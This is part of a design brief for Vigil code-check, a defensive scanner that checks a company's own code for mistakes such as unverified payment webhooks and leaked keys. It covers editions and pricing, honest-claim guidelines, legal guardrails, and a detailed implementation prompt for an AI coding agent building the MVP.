- Rule packs per stack, community rule contributions with fixtures required.

---

## 6. Pricing, positioning, honest claims, guardrails

### Editions fit

| | Community (free, AGPL) | Pro / managed (planned, not shipped; from EUR 29/month per company) |
|---|---|---|
| All static rules, SARIF, GitHub Action, pre-commit, baseline | yes | yes |
| Telegram/email alerts, urgency bar, Send to tech | yes | yes |
| PROTECT snippets + self-hosted sensor ingest | yes | yes, plus managed collector (no server to run) |
| AI Explain / Draft fix | with your own key, off by default | included quota, on by choice |
| Monitoring dashboard across repos/apps, monthly PDF | no | yes |
| Setup service (available now, from EUR 290 + VAT) | can include code-check onboarding and baseline | n/a |

Positioning: **"Vigil checks your own app's code for the mistakes that cost small companies money and
data: forged payments, open databases, leaked keys. Free, open source, runs on your machine."**
It complements, not replaces, GitHub code scanning/Dependabot: our edge is stack-specific checks
(Supabase RLS, payment webhooks, vibe-coded patterns), plain-language urgency, and a human escalation
path to a tech.

### Allowed claims

- "Finds common security mistakes in your own code, such as unverified payment webhooks, Supabase tables
  without RLS, leaked keys and vulnerable dependencies."
- "Runs offline on your machine; your code is not uploaded."
- "Optional AI explains findings and drafts fixes that you approve."
- "Every finding comes with a fix and an urgency level."
- List the exact rules shipped (from `vigil code-check rules`).

### Never claim

- "Finds all vulnerabilities", "covers all possible attacks", "makes your app secure/compliant".
- "AI-powered detection" (detection is rules; AI only explains and drafts).
- "Auto-fixes your code" (fixes are drafts a human applies).
- "Blocks attacks" for PROTECT (it reports; the app's own checks block).
- Any customer count, logo or testimonial not real; Pro features as available before they ship.
- That it scans third-party apps, sites or repositories.

Every report footer: "code-check is a set of heuristics. No findings does not mean no vulnerabilities."

### Legal and ethical guardrails

- **Own code only**: CLI reads local paths; no remote fetch of repos; probe restricted to localhost,
  private ranges or ScopeGuard-verified hosts; all runs audit-logged.
- **No offensive content**: rules contain detection patterns and fixes, never payloads; the probe uses
  benign, clearly marked requests; contributions with exploit code are rejected (CONTRIBUTING note).
- **Secrets**: never printed, never stored in state, never sent to AI; redaction tested.
- **AI data flow**: opt-in, user's key, minimal redacted snippets, provider named in config and audit
  log; local-model option for code that must not leave the machine.
- **Licences**: AGPL core; MIT/Apache snippets for embedding in user apps; no Semgrep Registry rules;
  attribution for OSV (CC-BY-4.0) and any adapted gitleaks patterns (MIT).
- **GDPR (PROTECT)**: data minimisation, hashed/truncated IPs by default, retention configurable, the
  user is controller; document it in the snippet README.
- **Responsibility**: findings are prompts to look, not verdicts; no warranty (AGPL section 15/16);
  `SECURITY.md` for reporting bugs in Vigil itself.

---

## 7. Ready-to-paste prompt for the implementing agent (MVP)

```text
You are implementing the MVP of `vigil code-check` in the Vigil repository.

CONTEXT
- Repo: this repository (Python 3.11+, package `vigil-security`, CLI `vigil`
  built with typer, state in SQLite, AGPL-3.0). Read first: README.md, docs/architecture.md,
  docs/design/code-check-brief.md (THIS DESIGN; sections 3, 4 and 5 are your spec),
  src/vigil/models.py (Finding, Severity, fingerprint), src/vigil/state.py (record, triage, audit),
  src/vigil/report.py, src/vigil/notify.py, src/vigil/cli.py, src/vigil/tooling.py.
- The urgency bar and "Send to tech" live on branch `urgency-tech` (worktree
  separate worktree): src/vigil/urgency.py and src/vigil/telegram.py.
  Check `git branch --contains` / `git log main..urgency-tech`. If urgency-tech is not merged into main,
  create your branch `feat/code-check` FROM `urgency-tech`; otherwise from main. Do not modify the
  urgency-tech worktree itself.
- Vigil is a DEFENSIVE tool for small companies. code-check analyses code the user has on disk.
  It never sends traffic to third parties and never contains exploit code.

CONSTRAINTS
1. Defensive only: no payloads, no exploit/PoC code, no feature that fetches or scans other people's
   repos or hosts. Rules contain detection patterns and fix text only.
2. Offline by default: `vigil code-check` makes no network calls. The only network command in the MVP
   is `vigil code-check update-db` (OSV download), plus existing notify channels when `--notify` is set.
   Write a test that fails on any network call during a scan.
3. No new heavy dependencies. Use the stdlib and existing deps (pyyaml, typer, httpx for update-db only).
   Any new dependency needs a one-paragraph justification in the commit message and must be
   AGPL-compatible. Do not add tree-sitter, semgrep, opengrep or gitleaks in the MVP. Never copy
   Semgrep Registry rules (incompatible licence). If you adapt gitleaks regexes (MIT), add attribution.
4. Never print, store, log or send secret values: redact to provider + first 4 chars + length in every
   output (Markdown, JSON, SARIF, Telegram, audit log). Test it.
5. Do not commit real-looking secrets, even in fixtures: generate secret-bearing fixture files at test
   time from split strings into a tmp dir.
6. Reuse the existing Finding model unchanged: source "code-check", key "<RULE>:<relpath>:<anchor>"
   where anchor = short hash of normalised matched text + enclosing symbol (NOT the line number);
   detail includes "Confidence: <level>." and "Rule urgency: <n>."; severity from urgency
   (5 CRITICAL, 4 HIGH, 3 MEDIUM, 2 LOW). Add a "code-check" branch to urgency.level() capping by
   confidence (low<=3, medium<=4) and a code-check branch to telegram.tech_steps().
7. Do not change the behaviour of existing commands when no `code_check` config is present.
   All existing tests must pass.
8. Git rules: work on branch `feat/code-check`; small, focused commits with clear messages;
   NO "Co-Authored-By" or any AI/Claude/Anthropic attribution lines in commits; do NOT push;
   do NOT open PRs; do NOT deploy or publish to PyPI; do not touch the docs/design brief except to
   fix factual errors you discover (note them in your final report).

STEPS
1. Read the files listed in CONTEXT. Write a short plan (files to add/change) in your first message
   and then proceed without waiting.
2. Package skeleton: src/vigil/codecheck/ with walker.py (git ls-files aware, excludes, 1 MB cap,
   .vigilignore), stack.py (detect Next.js app/pages router, Vite/React, Express, FastAPI/Flask/Django,
   Supabase, Firebase, Stripe/Lemon Squeezy/PayPal/Paddle; classify client vs server files:
   'use client', Vite src/, 'use server', app/**/route.*, pages/api/**), rules.py (YAML loader + schema
   validation + combinators: regex, all/any/not, inside-file/not-inside-file, in-client-file/in-server-file,
   path globs, stacks), engine.py (run rules -> Match -> Finding, grouping per rule per file),
   redact.py, anchors.py, baseline.py (baseline file + inline `vigil-ignore <RULE>: <reason>`),
   sarif.py, and python checks: sql_migrations.py (SUPA-001/002/003-in-SQL), lockfiles.py + osv.py
   (DEP-001 with a local SQLite index built by update-db; KEV/EPSS enrichment from existing modules
   when cached data is available, otherwise skip enrichment, never fetch during a scan).
3. Implement the 15 MVP rules exactly as specified in section 5 of the brief (ids, confidence,
   default urgency, fix text, docs URL placeholder). Each YAML rule embeds `examples: {bad, good}`.
4. CLI (typer): `vigil code-check [PATH]` with --format md|json|sarif, --output, --min-confidence,
   --fail-on, --baseline, --update-baseline, --new-only, --staged, --changed REF, --rules, --notify;
   `vigil code-check rules`; `vigil code-check update-db --ecosystems`. Exit codes 0/1/2 as in 4.6.
5. Integration: `code_check:` block in config.py (paths, name, min_confidence, exclude, auth_helpers,
   webhook_verifiers); `vigil watch` runs code-check on configured paths, records findings in State
   (new-only alerts), and auto-resolves findings that no longer match (audit-logged note
   "no longer found by code-check"). Telegram: one summary message per run with counts by urgency
   and top cards. Update vigil.example.yaml.
6. Delivery templates: .pre-commit-hooks.yaml (hook id vigil-code-check, --staged --fail-on 5) and
   action/code-check/action.yml (composite: pip install, run with --format sarif, upload with
   github/codeql-action/upload-sarif pinned to a full commit SHA; input fail-on).
7. Tests (pytest) under tests/codecheck/ with fixtures under tests/fixtures/code_check/:
   per-rule vulnerable/fixed pairs, composite apps vibe-shop-{vulnerable,fixed} (Next.js + Supabase +
   Stripe) and py-saas-{vulnerable,fixed} (FastAPI + Stripe + SQL + JWT), golden JSON of expected
   findings, plus tests for: YAML examples, no-network, redaction across all outputs, fingerprint
   stability under line shifts, baseline/new-only, inline ignore requires reason, SARIF schema validity
   (vendor the 2.1.0 schema JSON under tests), urgency caps, existing behaviour unchanged, performance
   (fixture suite < 2 s).
8. Docs: README section "Code check (your own code)" with honest claims only (see brief section 6,
   "Never claim"), docs/code-check/rules.md generated from rule metadata, CHANGELOG entry
   (Unreleased), architecture.md rows for the new components.
9. Run the full test suite and `vigil code-check tests/fixtures/code_check/vibe-shop-vulnerable` and
   `.../vibe-shop-fixed`; paste the summaries in your final report.

DEFINITION OF DONE
- All 15 MVP rules implemented, each with passing vulnerable/fixed fixtures and embedded examples.
- Composite fixture golden files match; fixed apps produce zero MVP findings.
- `pytest` green, including all pre-existing tests; no network during scans (tested); no secret value
  in any output (tested); fingerprints stable under line shifts (tested); SARIF validates.
- `vigil code-check --help`, `rules`, `update-db` work; Markdown/JSON/SARIF outputs render; exit codes
  correct; `vigil watch` with and without `code_check` config works.
- No new runtime dependency (or each one justified and AGPL-compatible).
- Commits on `feat/code-check`, none with AI co-author/attribution lines, nothing pushed.
- Final report: what was built, files changed, test results, known false-positive sources, anything
  in the brief that turned out wrong or impractical, and suggested next steps for v2.
```
